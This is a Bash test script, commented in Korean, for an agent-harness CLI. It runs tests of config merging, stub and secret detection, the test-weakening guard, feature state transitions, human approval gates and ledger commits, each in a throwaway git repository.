#!/usr/bin/env bash
#
# tests/run.sh — 결정론 부품 테스트. 테스트마다 임시 git 저장소를 새로 만든다.
#   bash tests/run.sh            전체
#   bash tests/run.sh 이름패턴    이름에 패턴이 들어간 테스트만
#
set -uo pipefail
# 이 컴퓨터의 Figma 키가 시험에 새지 않게 — 있으면 loop run 이 Figma 에이전트에 서버를 붙인다(lib/agents.sh, docs/design/agent-mcp.md)
unset FIGMA_API_KEY

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
HARNESS="$ROOT/bin/harness"
source "$ROOT/lib/platform.sh"
FILTER="${1:-}"
PASSED=0
FAILED=0
FAILED_NAMES=()

# ── 픽스처 ──────────────────────────────────────────────────────────
# 작은 JS 프로젝트: src/ 소스, tests/ 테스트. testGuard 패턴은 project.json 에서 준다.
make_project() {
  local dir
  dir="$(mktemp -d)"
  cd "$dir" || exit 1
  git init -q
  git config user.email test@example.com
  git config user.name test
  mkdir -p src tests
  echo 'export const add = (a, b) => a + b;' > src/math.js
  printf 'test("adds", () => {\n  expect(add(1, 2)).toBe(3);\n  expect(add(0, 0)).toBe(0);\n});\n' > tests/math.test.js
  bash "$HARNESS" init --preset generic --no-git-hooks >/dev/null 2>&1
  jq '. + {
        testGuard: {testCasePattern: "\\btest\\(", assertionPattern: "\\bexpect\\(", skipPattern: "\\btest\\.skip\\("},
        loop: {maxAttempts: 3, repeatLimit: 2},
        approval: {riskGlobs: ["*payment*"]}
      }' .harness/project.json > .harness/p.tmp && mv .harness/p.tmp .harness/project.json
  git add -A && git commit -qm init
}

cleanup_project() { cd /; rm -rf "$1"; }

# delete_lines <pattern> <file> — sed -i 는 BSD·GNU 문법이 달라서 쓰지 않는다
delete_lines() { grep -v -- "$1" "$2" > "$2.tmp" || true; mv "$2.tmp" "$2"; }

h() { bash "$HARNESS" "$@"; }
# 하네스가 보는 프로젝트 루트(git 최상위). Windows 의 git 은 C:/… 로 내서 $PWD(/c/…)와 표기가 다르다.
project_root() { git rev-parse --show-toplevel; }

# claude · uimatch 같은 외부 도구를 숨긴 PATH. 하네스가 꼭 쓰는 jq 는 남긴다(Windows 에서는 /usr/bin 밖에 있다).
path_without_extras() {
  local dir
  dir="$(mktemp -d)"
  printf '#!/bin/sh\nexec "%s" "$@"\n' "$(type -P jq)" > "$dir/jq"
  # Windows Git Bash 의 git 은 /usr/bin 이 아니라 /mingw64/bin 에 있다 — 빼면 "필요한 명령이 없다: git" 으로 멈췄다(Windows CI)
  printf '#!/bin/sh\nexec "%s" "$@"\n' "$(type -P git)" > "$dir/git"
  chmod +x "$dir/jq" "$dir/git"
  printf '/usr/bin:/bin:%s\n' "$dir"
}

# 이 기계의 claude 대신 쓰는 기본 가짜. 플러그인은 사용자 범위로 설치돼 있다고 답하고, 다른 호출은 실패(읽지 못함)로 답한다.
#   테스트가 이 기계의 플러그인 설치 · MCP 연결에 흔들리지 않게. 개별 테스트는 자기 가짜를 PATH 앞에 둔다.
DEFAULT_CLAUDE_DIR="$(mktemp -d)"
cat > "$DEFAULT_CLAUDE_DIR/claude" <<'FAKE'
#!/usr/bin/env bash
[[ "$1 $2 $3" == "plugin list --json" ]] && { echo '[{"id":"agent-harness@agent-harness","scope":"user"}]'; exit 0; }
exit 1
FAKE
chmod +x "$DEFAULT_CLAUDE_DIR/claude"
export PATH="$DEFAULT_CLAUDE_DIR:$PATH"

status_of() { jq -r --arg id "$1" '.features[] | select(.id == $id) | .status' .harness/features.json; }
field_of() { jq -r --arg id "$1" --arg f "$2" '.features[] | select(.id == $id) | .[$f]' .harness/features.json; }

# ── 단언 ────────────────────────────────────────────────────────────
# 단언 실패는 플래그로 기록한다. set -e 에 기대지 않는다
# (if 조건 안에서 실행되면 bash 가 set -e 를 끄므로 중간 단언이 무시된다).
CURRENT_TEST_FAILED=0
fail() { printf '    ✗ %s\n' "$*"; CURRENT_TEST_FAILED=1; return 0; }
assert_eq() { [[ "$1" == "$2" ]] || fail "기대 '$2', 실제 '$1' ${3:-}"; }
assert_contains() { [[ "$1" == *"$2"* ]] || fail "'$2' 가 없다: ${1:0:300}"; }
assert_not_contains() { [[ "$1" != *"$2"* ]] || fail "'$2' 가 있으면 안 된다"; }
# 없는 명령 · 함수를 부르면(종료 127) 실패로 잡는다. 오타 난 단언 함수(assert_containz)를 부른 시험이 ✓ 로 지나갔다
#   (하네스 스스로 찾은 것 15, docs/research/anneal.md — google/anneal 의 검사기 self-canary 와 같은 생각). set -E 로 함수 · 서브셸에도.
set -E
trap '[[ $? -eq 127 ]] && fail "없는 명령 · 함수를 불렀다(종료 127) — 단언 함수 이름의 오타인지 본다"' ERR

assert_exit() {  # assert_exit <expected> <command...>
  local expected="$1" actual=0; shift
  "$@" >/dev/null 2>&1 || actual=$?
  [[ "$actual" == "$expected" ]] || fail "종료 코드 기대 $expected, 실제 $actual: $*"
}

run_test() {  # run_test <name>
  local name="$1" dir
  [[ -n "$FILTER" && "$name" != *"$FILTER"* ]] && return
  dir="$(pwd)"
  make_project
  local project="$PWD"
  CURRENT_TEST_FAILED=0
  # HARNESS_TEST_TIMES=1 이면 시험마다 시작을 찍고 걸린 초를 붙인다 — CI 러너가 시험 중에 죽으면 마지막 "▶" 가 범인이다(T32)
  local started=$SECONDS
  [[ -n "${HARNESS_TEST_TIMES:-}" ]] && printf '  ▶ %s\n' "$name"
  "$name"
  local took=""
  [[ -n "${HARNESS_TEST_TIMES:-}" ]] && took=" ($((SECONDS - started))s)"
  if [[ "$CURRENT_TEST_FAILED" -eq 0 ]]; then
    PASSED=$((PASSED + 1)); printf '  ✓ %s%s\n' "$name" "$took"
  else
    FAILED=$((FAILED + 1)); FAILED_NAMES+=("$name"); printf '  ✗ %s%s\n' "$name" "$took"
  fi
  cleanup_project "$project"
  cd "$dir" || true
}

# ── 설정 ────────────────────────────────────────────────────────────
test_config_merges_defaults_preset_and_project() {
  assert_eq "$(h config .loop.maxAttempts)" "3"
  assert_eq "$(h config .loop.maxIterations)" "20"            # defaults 에서
  assert_eq "$(h config -r .testGuard.assertionPattern)" '\bexpect\('   # project 에서
}

test_spring_preset_carries_java_criteria() {
  jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h config -r '.review.footguns[0].id')" "tx-self-invocation"
  assert_eq "$(h config -r .rules.maxFileLines)" "200"
}

# ── check ───────────────────────────────────────────────────────────
test_check_blocks_stub_marker() {
  echo '// TODO: 나중에' >> src/math.js
  assert_exit 1 h check src/math.js
}

test_check_only_warns_on_soft_korean_marker() {
  printf '/**\n * 추후 리포트 인프라.\n */\n' >> src/math.js
  assert_contains "$(h check src/math.js)" "[marker]"
  assert_exit 0 h check src/math.js
}

test_check_warns_on_hardcoded_values_from_nextjs_preset() {
  jq '.preset = "nextjs"' .harness/project.json > p && mv p .harness/project.json
  mkdir -p src/app
  cat > src/app/page.tsx <<'TSX'
const products = [{ id: 1, name: "키보드" }];
export default function Page() {
  return <h1 className="text-[#333] p-[18px]" style={{ color: "#1a2b3c" }}>{products.length}</h1>;
}
fetch("http://localhost:8080/api");
TSX
  local out
  out="$(h check src/app/page.tsx)"
  assert_contains "$out" "[hardcode:tailwind-arbitrary]"
  assert_contains "$out" "[hardcode:hex-color]"
  assert_contains "$out" "[hardcode:data-literal]"
  assert_contains "$out" "[hardcode:localhost-url]"
  assert_exit 0 h check src/app/page.tsx
}

test_check_hardcode_patterns_are_quiet_on_clean_code() {
  jq '.preset = "nextjs"' .harness/project.json > p && mv p .harness/project.json
  mkdir -p src/app
  printf 'export default function Page({ items }: { items: string[] }) {\n  return <ul className="p-4 text-gray-800">{items.map((i) => <li key={i}>{i}</li>)}</ul>;\n}\n' > src/app/page.tsx
  assert_eq "$(h check src/app/page.tsx | grep -c hardcode || true)" "0"
}

test_check_blocks_hardcoded_secret() {
  echo 'const apiKey = "k3y-live-abcdef123456";' >> src/math.js
  assert_exit 1 h check src/math.js
}

test_check_ignores_secret_from_env() {
  echo 'const apiKey = process.env.API_KEY || "fallback-value-123";' >> src/math.js
  assert_exit 0 h check src/math.js
}

test_check_ignores_test_files() {
  echo '// TODO: 테스트 보강' >> tests/math.test.js
  assert_exit 0 h check tests/math.test.js
}

test_check_warns_on_size_without_blocking() {
  jq '.rules = {maxFileLines: 2}' .harness/project.json > p && mv p .harness/project.json
  printf 'a\nb\nc\n' >> src/math.js
  local out
  out="$(h check src/math.js)"
  assert_contains "$out" "[size]"
  assert_exit 0 h check src/math.js
}

# 차단은 새로 더한 줄에만 한다(T39) — 하네스 없이 자란 저장소의 원래 있던 줄 때문에 무엇을 고쳐도 막히던 결함
legacy_file() {  # 원래 있던 차단 항목 셋(빈 구현 · TODO · 비밀값 의심)이 든 파일을 기준에 넣는다
  printf 'export function old() { throw new NotImplementedError(); }\n// TODO: 옛 메모\nconst apiKey = "legacy-value-0001";\nexport const size = 1;\n' > src/legacy.js
  git add -A && git commit -qm "원래 있던 코드"
}
test_check_blocks_only_newly_added_lines() {
  legacy_file
  echo 'export const extra = 2;' >> src/legacy.js
  local out
  out="$(h check 2>&1)" || fail "원래 있던 줄 때문에 막았다: $out"
  assert_contains "$out" "원래 있던 차단 항목 3줄(파일 1개)은 막지 않았다 — 이번 변경 전부터"
  assert_exit 0 h check src/legacy.js "(편집 훅처럼 파일을 줘도 같다)"
  git add -A; assert_exit 0 h check --staged
  # 새로 더한 것은 줄 번호까지 짚어 막는다 — 글이 원래 있던 줄과 같아도
  printf '// TODO: 옛 메모\nconst %s = "k3y-live-abcdef";\n' secret >> src/legacy.js   # 이름을 나눠 적는다 — 비밀값 검사 도구가 이 시험을 짚지 않게
  out="$(h check 2>&1)" && fail "새로 더한 줄을 지나쳤다"
  assert_contains "$out" "6:// TODO: 옛 메모"
  assert_not_contains "$out" "2:// TODO: 옛 메모"
  assert_contains "$out" "하드코딩 의심(7번째 줄)"
  assert_not_contains "$out" "k3y-live" "(값은 찍지 않는다 — 출력이 기록에 남는다)"
  git add -A; assert_exit 1 h check --staged
}

test_check_lets_moved_lines_pass() {
  legacy_file
  # 함수를 새 파일로 옮긴다(들여쓰기도 바뀐다) — 더한 것이 아니다
  { echo 'export const box = {'; echo '  old() { throw new NotImplementedError(); },'; echo '};'; } > src/shape.js
  git add -A && git commit -qm "모양"
  delete_lines 'export function old' src/legacy.js
  printf '    export function old() { throw new NotImplementedError(); }\n' > src/moved.js
  assert_exit 0 h check
  # 하나를 옮기며 둘로 늘리면 는 만큼은 새것이다
  printf 'export function old() { throw new NotImplementedError(); }\n' >> src/moved.js
  assert_exit 1 h check
}

# 커밋하지 않는 운용: 기준선 트리가 기준이다. 추적하지 않는 파일도 줄 단위로 견준다
test_check_compares_lines_with_baseline_without_commits() {
  use_ledger_mode
  drop_all_commits
  git rm -q -r --cached . >/dev/null
  echo '// TODO: 원래 있던 것' > src/legacy.js
  h feature preflight >/dev/null 2>&1
  echo 'export const a = 1;' >> src/legacy.js
  assert_exit 0 h check
  echo '// TODO: 새것' >> src/legacy.js
  assert_exit 1 h check
}

# --all(CI · pre-push · Stop 훅)의 기준은 하네스를 끼운 커밋이다. 그 커밋을 알 수 없으면(얕은 복제) 모두 막는다
test_check_all_accepts_what_was_there_before_the_harness() {
  local repo out
  repo="$(mktemp -d)"; cp -R .harness "$repo/harness-copy"
  ( cd "$repo" && git init -q -b main && git config user.email t@example.com && git config user.name t && mkdir src
    printf '// TODO: 하네스 전\n' > src/a.js; git add src && git commit -qm "하네스 전"
    mv harness-copy .harness && git add -A && git commit -qm "하네스를 끼움"
    printf 'export const b = 1;\n' > src/b.js; git add -A && git commit -qm "뒤에 더함" )
  out="$(cd "$repo" && bash "$HARNESS" check --all 2>&1)" || fail "하네스를 끼우기 전부터 있던 줄로 막았다: $out"
  assert_contains "$out" "원래 있던 차단 항목 1줄(파일 1개)은 막지 않았다 — 하네스를 끼우기 전부터"
  git clone -q --depth 1 "file://$repo" "$repo/shallow"
  ( cd "$repo/shallow" && bash "$HARNESS" check --all >/dev/null 2>&1 ) && fail "얕은 복제에서 모든 줄을 원래 있던 것으로 봤다"
  ( cd "$repo" && printf '// TODO: 끼운 뒤\n' >> src/b.js && git add -A && git commit -qm "끼운 뒤" )
  ( cd "$repo" && bash "$HARNESS" check --all >/dev/null 2>&1 ) && fail "끼운 뒤에 커밋된 TODO 를 지나쳤다"
  rm -rf "$repo"
}

# token="낱말" 은 이름표다(작업 이름 · CSS 변수) — 숫자가 섞인 값만 비밀값으로 의심한다
test_check_word_tokens_are_not_secrets() {
  printf 'export const a = f({ token: "value_counts" });\nconst token = "groupby-aggregate";\n' > src/names.js
  assert_exit 0 h check src/names.js
  printf 'const %s = "ghx-9f8e7d6c5b4a";\n' token > src/names.js
  assert_exit 1 h check src/names.js
  printf 'const password = "onlyletters";\n' > src/names.js
  assert_exit 1 h check src/names.js "(다른 이름은 글자만이어도 의심한다)"
}

# ── test-guard ──────────────────────────────────────────────────────
test_guard_passes_when_tests_grow() {
  printf 'test("zero", () => { expect(add(0, 1)).toBe(1); });\n' > tests/extra.test.js
  assert_exit 0 h test-guard
}

test_guard_fails_when_assertion_removed() {
  delete_lines 'add(0, 0)' tests/math.test.js
  assert_exit 1 h test-guard
  assert_contains "$(h test-guard --json)" '"weakened":true'
}

test_guard_fails_when_test_file_deleted() {
  rm tests/math.test.js
  assert_exit 1 h test-guard
}

test_guard_fails_when_skip_added() {
  printf 'test.skip("later", () => { expect(1).toBe(1); });\n' >> tests/math.test.js
  assert_exit 1 h test-guard
}

test_guard_only_warns_when_assertion_moves_between_files() {
  delete_lines 'add(0, 0)' tests/math.test.js
  printf 'test("moved", () => { expect(add(0, 0)).toBe(0); });\n' > tests/zero.test.js
  # 합계는 케이스 1→2, assertion 2→2 라서 실패가 아니다. math.test.js 의 감소는 경고만 한다.
  local out
  out="$(h test-guard --json)"
  assert_contains "$out" '"weakened":false'
  assert_contains "$out" 'assertion 감소: tests/math.test.js'
}

# ── feature: 상태 전이 ───────────────────────────────────────────────
add_feature() { h feature add --id "$1" --desc "$2" --acceptance "$3" >/dev/null 2>&1; git add -A; git commit -qm "add $1"; }

# 결정론 게이트와 독립 검증 승인까지 (기록 직전 상태로)
verify_and_review() { h feature verify "$1" >/dev/null 2>&1; h feature review "$1" --approve >/dev/null 2>&1; }

parked_ref_of() { jq -r --arg id "$1" '.features[] | select(.id == $id) | .parked.ref // ""' .harness/features.json; }

test_feature_verify_review_record_marks_passing() {
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  assert_exit 0 h feature verify sub
  assert_eq "$(status_of sub)" "verified"
  assert_exit 2 h feature record sub "(독립 검증 전에는 기록할 수 없다)"
  assert_exit 0 h feature review sub --approve --reason "기준 위반 없음"
  assert_eq "$(status_of sub)" "reviewed"
  assert_exit 0 h feature record sub
  assert_eq "$(status_of sub)" "passing"
  assert_contains "$(git log -1 --format=%s)" "feat(sub)"
  assert_eq "$(git status --porcelain)" ""
}

test_feature_failure_increments_attempts_and_keeps_pending() {
  add_feature mul "곱하기" 'grep -q "mul" src/math.js'
  assert_exit 1 h feature verify mul
  assert_eq "$(status_of mul)" "pending"
  assert_eq "$(field_of mul attempts)" "1"
  assert_eq "$(field_of mul lastFailure)" "acceptance 실패"
}

test_feature_same_failure_twice_blocks() {
  add_feature mul "곱하기" 'grep -q "mul" src/math.js'
  h feature verify mul >/dev/null 2>&1 || true
  h feature verify mul >/dev/null 2>&1 || true
  assert_eq "$(status_of mul)" "blocked" "(같은 실패 2회)"
  assert_eq "$(field_of mul repeats)" "2"
}

test_feature_different_failures_block_at_max_attempts() {
  add_feature mul "곱하기" 'echo "attempt $(cat .n 2>/dev/null)"; exit 1'
  local i
  for i in a b c; do echo "$i" > .n; h feature verify mul >/dev/null 2>&1 || true; done
  assert_eq "$(field_of mul attempts)" "3"
  assert_eq "$(status_of mul)" "blocked" "(서로 다른 실패 3회 = 최대 시도)"
}

test_feature_weakened_tests_fail_verify() {
  add_feature noop "아무것도 안 함" 'true'
  delete_lines 'add(0, 0)' tests/math.test.js
  assert_exit 1 h feature verify noop
  assert_eq "$(field_of noop lastFailure)" "테스트 약화 실패"
}

test_feature_reject_records_review_failure() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  assert_exit 0 h feature reject sub --reason "과설계"
  assert_eq "$(status_of sub)" "pending"
  assert_contains "$(field_of sub lastFailure)" "리뷰 반려: 과설계"
}

test_feature_commit_waits_for_approval_on_risky_file() {
  add_feature pay "결제" 'test -f src/payment.js'
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay
  assert_exit 0 h feature record pay
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(git log -1 --format=%s)" "add pay" "(아직 커밋하면 안 됨)"
  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
  assert_contains "$(git log -1 --format=%b)" "사람 승인"
}

test_feature_commit_rolls_back_when_git_hook_blocks() {
  add_feature sub "빼기" 'true'
  # 게이트를 통과한 변경을 프로젝트의 pre-commit 이 막는 경우. stub 마커는 이제 게이트의 check 가 먼저 잡으니(T12),
  #   게이트와 상관없이 늘 막는 훅으로 "커밋이 막혔을 때 되돌리고 보관하는가" 만 본다
  local hooks
  hooks="$(mktemp -d)"
  printf '#!/bin/sh\necho "프로젝트 훅이 막았다" >&2\nexit 1\n' > "$hooks/pre-commit" && chmod +x "$hooks/pre-commit"
  git config core.hooksPath "$hooks"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub
  assert_exit 1 h feature record sub
  assert_eq "$(status_of sub)" "blocked" "(커밋 실패는 사람이 볼 수 있게 막힘으로)"
  assert_eq "$(field_of sub lastFailure)" "git 커밋 실패 (훅 차단 등)"
  assert_eq "$(git log -1 --format=%s)" "add sub"
  assert_eq "$(git status --porcelain -- src)" "" "(변경은 보관되고 트리는 깨끗해야 함)"
  assert_contains "$(git show harness/sub:src/math.js)" "export const sub"
  git config --unset core.hooksPath; rm -rf "$hooks"
}

# stub 마커가 든 변경은 게이트가 먼저 막는다 — git 훅까지 가지 않는다(T12)
test_gate_check_stops_stub_before_commit_hook() {
  add_feature sub "빼기" 'true'
  echo '// TODO: 임시' >> src/math.js
  assert_exit 1 h feature verify sub
  assert_eq "$(field_of sub lastFailure)" "check 실패"
}

# ── 보관: 통과 못 한 기능의 변경이 다음 커밋에 섞이지 않는다 ─────────
test_risky_change_is_parked_and_not_leaked_into_next_commit() {
  add_feature pay "결제" 'test -f src/payment.js'
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(test -e src/payment.js && echo leaked || echo clean)" "clean" "(작업 트리에서 빠져야 함)"
  assert_eq "$(parked_ref_of pay)" "harness/pay"

  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub; h feature record sub >/dev/null 2>&1
  assert_eq "$(status_of sub)" "passing"
  assert_eq "$(git show --name-only --format= HEAD | grep -c payment || true)" "0" "(결제 코드가 빼기 커밋에 섞이면 안 됨)"

  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
  assert_eq "$(test -f src/payment.js && echo ok)" "ok"
  assert_eq "$(git branch --list harness/pay)" "" "(승인 후 보관 브랜치 삭제)"
}

test_blocked_feature_changes_are_parked() {
  add_feature mul "곱하기" 'grep -q "const mul =" src/math.js'
  echo 'export const mull = 1;' >> src/math.js   # 틀린 구현: 실패가 반복돼 막힌다
  h feature verify mul >/dev/null 2>&1 || true
  h feature verify mul >/dev/null 2>&1 || true
  assert_eq "$(status_of mul)" "blocked"
  assert_eq "$(git status --porcelain -- src)" ""
  assert_contains "$(git show harness/mul:src/math.js)" "mull"
  assert_contains "$(h feature reset mul)" "harness/mul"
}

test_approve_refuses_dirty_tree() {
  add_feature pay "결제" 'test -f src/payment.js'
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  echo 'stray' > src/other.js
  assert_exit 2 h feature approve pay
  assert_eq "$(status_of pay)" "awaiting-approval"
}

# ── 앞 기능(dependsOn)과 원장 관리 (현장 보고 H2 · H7) ─────────────────
add_dependent() { h feature add --id "$1" --desc "$2" --acceptance "$3" --depends-on "$4" >/dev/null 2>&1; git add -A; git commit -qm "add $1"; }
ids_in_order() { jq -r '[.features[].id] | join(" ")' .harness/features.json; }

test_next_waits_until_dependency_is_recorded() {
  add_feature pay "결제" 'test -f src/payment.js'
  add_dependent receipt "영수증" 'test -f src/receipt.js' pay
  h feature move receipt --first >/dev/null
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(h feature next)" "" "(앞 기능이 승인 대기면 그 변경 없이 구현하지 않는다)"
  assert_eq "$(h feature next --json --limit 2)" "[]"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "- 대기: receipt ← pay(awaiting-approval)"
  h feature approve pay >/dev/null 2>&1
  assert_eq "$(h feature next)" "receipt"
}

test_dependencies_are_validated() {
  add_feature a "에이" 'true'
  assert_exit 2 h feature add --id b --desc 비 --acceptance true --depends-on nope
  assert_exit 2 h feature edit a --depends-on a
  add_dependent b "비" 'true' a
  assert_contains "$(h feature edit a --depends-on b 2>&1)" "순환 의존이 된다"
  assert_exit 0 h feature edit b --depends-on ''
  assert_eq "$(field_of b dependsOn)" "null" "(빈 값이면 지운다)"
}

test_edit_reopens_judged_feature_and_keeps_passing_definition() {
  add_feature sub "빼기" 'true'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  h feature verify sub >/dev/null 2>&1
  assert_eq "$(status_of sub)" "verified"
  h feature edit sub --acceptance 'grep -q "const sub" src/math.js' --design docs/sub.md >/dev/null
  assert_eq "$(status_of sub)" "pending" "(완료 기준이 바뀌면 게이트부터 다시)"
  assert_contains "$(field_of sub lastFailure)" "완료 기준"
  h feature edit sub --design '' >/dev/null
  assert_eq "$(field_of sub designDoc)" "null"
  verify_and_review sub; h feature record sub >/dev/null 2>&1
  assert_exit 2 h feature edit sub --desc "다른 뜻"
  assert_exit 0 h feature edit sub --depends-on ''
}

test_remove_refuses_dependents_and_work_in_progress() {
  add_feature a "에이" 'true'
  add_dependent b "비" 'true' a
  assert_contains "$(h feature remove a 2>&1)" "b 이(가) a 에 의존한다"
  h feature start b >/dev/null
  assert_contains "$(h feature remove b 2>&1)" "진행 중"
  h feature reset b >/dev/null
  assert_exit 0 h feature remove b
  assert_eq "$(ids_in_order)" "a"
}

test_move_reorders_queue() {
  add_feature a "에이" 'true'; add_feature b "비" 'true'; add_feature c "씨" 'true'
  h feature move c --first >/dev/null;    assert_eq "$(ids_in_order)" "c a b"
  h feature move c --after b >/dev/null;  assert_eq "$(ids_in_order)" "a b c"
  h feature move a --before c >/dev/null; assert_eq "$(ids_in_order)" "b a c"
  h feature move b --last >/dev/null;     assert_eq "$(ids_in_order)" "a c b"
  assert_exit 2 h feature move a --before a
  # 미루기는 순서만 바꾼다 — 할 일이 없으면 루프가 그 기능도 고른다. 고르지 않게 하는 길을 그 자리에서 알린다(현장 보고 Z7)
  assert_contains "$(h feature move a --last)" "순서만 바꾼다"
  assert_contains "$(h feature move a --last)" "human add"
}

# ── 읽기와 시작을 나눈다 (현장 보고 H6) ────────────────────────────────
test_prompt_implement_only_reads_and_start_marks() {
  add_feature sub "빼기" 'true'
  local before
  before="$(cat .harness/features.json)"
  h prompt implement sub >/dev/null; h feature brief sub >/dev/null
  assert_eq "$(cat .harness/features.json)" "$before" "(지시문을 보는 것만으로 기능이 잡히지 않는다)"
  assert_eq "$(h feature start sub)" "$(h prompt implement sub)" "(같은 지시문)"
  assert_eq "$(jq -r '.features[0].implementedUnder.mode' .harness/features.json)" "sequential"
}

# ── 루프 끝 원장 커밋 (현장 보고 H8) ───────────────────────────────────
test_loop_end_commits_only_the_ledger() {
  add_feature a "에이" 'true'
  h feature edit a --desc "바뀐 설명" >/dev/null
  echo '// 사람이 고치던 것' >> src/math.js
  local out
  out="$(h trace report --stop-reason all-done --json)"
  assert_eq "$(jq -r '.ledgerCommit | type' <<<"$out")" "string"
  assert_eq "$(git show --name-only --format= HEAD)" ".harness/features.json" "(다른 파일은 담지 않는다)"
  assert_contains "$(git log -1 --format=%s)" "루프 종료(all-done)"
  assert_contains "$(git status --porcelain)" "src/math.js"
  assert_eq "$(h trace report --stop-reason all-done --json | jq -r .ledgerCommit)" "null" "(바뀐 게 없으면 커밋하지 않는다)"
  assert_eq "$(h trace report --json | jq -r .ledgerCommit)" "null"
}

# ── 승인 전 게이트 (현장 보고 H9) ─────────────────────────────────────
test_approve_runs_gates_before_committing() {
  add_feature pay "결제" 'grep -q "ok" src/payment.js'
  echo 'export const pay = () => "ok";' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  local before
  # 승인 시점의 컴파일이 결제 코드를 거부한다고 치자. 한 줄을 출력한다 — 출력 없는 실패는 로그 대신 종료 코드를 남긴다(T15)
  printf 'echo "compile: payment rejected"\ntest ! -e src/payment.js\n' > guard.sh
  jq '.build.compileCommand = "bash guard.sh"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "컴파일 조건"
  before="$(git rev-parse HEAD)"
  assert_contains "$(h feature approve pay 2>&1)" "승인 전 게이트 실패(컴파일)"
  assert_eq "$(git rev-parse HEAD)" "$before" "(커밋하지 않는다)"
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(git status --porcelain)" "" "(되가져온 변경을 다시 뺀다)"
  assert_eq "$(parked_ref_of pay)" "harness/pay"
  assert_eq "$(grep '"event":"approve"' .harness/trace.jsonl | tail -1 | jq -r .log)" ".harness/runs/gate/pay.log" \
    "(승인 게이트가 실패해도 전체 출력을 남긴다 — 현장 보고 X2 는 원인을 알 수 없었다)"
  jq '.build.compileCommand = ""' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "되돌림"
  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
}

test_approve_gate_failure_restores_tree_without_commits() {
  use_ledger_mode
  add_feature pay "결제" 'grep -q "ok" src/payment.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const pay = () => "ok";' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  jq '.build.compileCommand = "test ! -e src/payment.js"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_exit 1 h feature approve pay
  assert_eq "$(test -e src/payment.js && echo applied || echo clean)" "clean" "(패치를 되돌린다)"
  assert_eq "$(status_of pay)" "awaiting-approval"
}

# ── 낡은 질문 (현장 보고 H11) ─────────────────────────────────────────
test_question_shows_commits_since_it_was_asked() {
  add_feature cache "캐시" 'true'
  h feature ask cache --question "02 · 03 이 승인 대기인데 먼저 할까?" >/dev/null
  assert_eq "$(field_of cache askedAt | jq -r .head)" "$(git rev-parse --short HEAD)"
  assert_not_contains "$(h feature preflight 2>&1)" "질문은"
  git commit -qam "원장만" 2>/dev/null || true
  echo '// 다른 기능' >> src/math.js && git commit -qam "02 승인"
  assert_contains "$(h feature preflight --json | jq -r '.notes | join(" ")')" "판단 대기 cache 의 질문 (질문은"
  assert_contains "$(h feature preflight --json | jq -r '.notes | join(" ")')" "그 뒤 커밋 1개"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "그 뒤 커밋 1개"
  h feature decide cache --answer "먼저 한다" >/dev/null
  assert_eq "$(field_of cache askedAt)" "null"
}

test_report_flags_agent_fallback() {
  h trace report --stop-reason all-done --agents-fallback "agent-harness:harness-runner: agent type not found" >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "전용 에이전트를 띄우지 못해 기본 에이전트로 돌았다"
  assert_contains "$(cat .harness/runs/report.md)" "claude plugin update agent-harness@agent-harness"
}

test_loop_end_does_not_commit_without_auto_commit() {
  jq '.loop.autoCommit = false' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "커밋 없이"
  add_feature a "에이" 'true'
  h feature edit a --desc "바뀐 설명" >/dev/null
  assert_eq "$(h trace report --stop-reason all-done --json | jq -r .ledgerCommit)" "null"
  assert_contains "$(git status --porcelain)" "features.json"
}

# ── 판단 요청 ───────────────────────────────────────────────────────
test_ask_moves_feature_to_needs_decision() {
  add_feature cache "캐싱" 'true'
  assert_exit 0 h feature ask cache --question "Redis 와 메모리 캐시 중 무엇으로?"
  assert_eq "$(status_of cache)" "needs-decision"
  assert_eq "$(field_of cache question)" "Redis 와 메모리 캐시 중 무엇으로?"
  assert_eq "$(h feature next)" "" "(판단 대기 기능은 다시 선택되지 않음)"
  local out
  out="$(CLAUDE_PROJECT_DIR="$PWD" h hook session < /dev/null)"
  assert_contains "$(jq -r .hookSpecificOutput.additionalContext <<<"$out")" "판단 필요: cache"
}

test_decide_records_answer_and_requeues() {
  add_feature cache "캐싱" 'true'
  h feature ask cache --question "어디에?" >/dev/null 2>&1
  assert_exit 0 h feature decide cache --answer "Redis"
  assert_eq "$(status_of cache)" "pending"
  assert_eq "$(jq -c '.features[0].decisions' .harness/features.json)" '[{"question":"어디에?","answer":"Redis"}]'
  h feature ask cache --question "TTL?" >/dev/null 2>&1
  h feature decide cache --answer "10분" >/dev/null 2>&1
  assert_eq "$(jq -r '.features[0].decisions | length' .harness/features.json)" "2" "(결정은 누적)"
}

